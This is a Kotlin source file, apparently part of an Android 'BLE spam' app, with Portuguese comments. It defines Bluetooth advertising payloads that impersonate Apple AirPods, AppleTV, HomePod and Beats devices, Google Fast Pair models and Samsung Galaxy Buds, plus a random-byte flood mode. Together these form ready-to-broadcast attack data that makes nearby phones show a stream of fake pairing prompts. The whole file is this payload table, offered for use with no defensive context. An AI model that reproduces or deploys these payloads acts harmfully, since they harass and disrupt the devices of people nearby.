package ai.venice.blespam

import java.util.UUID

/**
 * Tabela de payloads de advertising.
 * O company ID vai no cabeçalho AD (0xFF) e o Android o injeta sozinho.
 */
object Payloads {

    const val APPLE_ID = 0x004C
    const val SAMSUNG_ID = 0x0075
    const val FASTPAIR_UUID = "0000fe2c-0000-1000-8000-00805f9b34fb"

    enum class Family { APPLE, FASTPAIR, SAMSUNG, FLOOD }

    class Profile(
        val family: Family,
        val label: String,
        val companyId: Int? = null,
        val serviceUuid: UUID? = null,
        val data: ByteArray
    )

    private fun b(vararg v: Int) = ByteArray(v.size) { v[it].toByte() }

    /** Continuity: 07 19 07 <modelo> + flags fixas. 15 bytes, cabe no limite legado. */
    private fun apple(model: Int, label: String) = Profile(
        Family.APPLE, label, APPLE_ID,
        null,
        b(0x07, 0x19, 0x07, model, 0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12)
    )

    /** Fast Pair: service data 0xFE2C + model ID de 3 bytes. */
    private fun fastPair(model: Int, label: String) = Profile(
        Family.FASTPAIR, label, null,
        UUID.fromString(FASTPAIR_UUID),
        b(model shr 16 and 0xFF, model shr 8 and 0xFF, model and 0xFF)
    )

    val ALL: List<Profile> = listOf(
        apple(0x01, "AppleTV"),
        apple(0x02, "AppleTV Setup"),
        apple(0x05, "HomePod"),
        apple(0x06, "HomePod Mini"),
        apple(0x07, "AirPods"),
        apple(0x0A, "AirPods Max"),
        apple(0x0E, "AirPods Pro"),
        apple(0x0F, "AirPods G2"),
        apple(0x13, "AirPods G3"),
        apple(0x14, "AirPods Pro 2"),
        apple(0x0B, "PowerBeats"),
        apple(0x0C, "PowerBeats Pro"),
        apple(0x0D, "Beats Solo Pro"),
        apple(0x11, "Beats Studio Buds"),
        apple(0x12, "Beats Fit Pro"),
        fastPair(0x0001F0, "Pixel Buds"),
        fastPair(0x00C95C, "FastPair C95C"),
        fastPair(0x00B727, "FastPair B727"),
        fastPair(0x0000C7, "FastPair 00C7"),
        Profile(Family.SAMSUNG, "Galaxy Buds", SAMSUNG_ID, null,
            b(0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0x03, 0x03))
    )

    fun forFamily(f: Family): List<Profile> = when (f) {
        Family.FLOOD -> listOf(
            Profile(Family.FLOOD, "raw flood", APPLE_ID, null,
                ByteArray(15) { (0..255).random().toByte() })
        )
        else -> ALL.filter { it.family == f }.ifEmpty { ALL }
    }
}
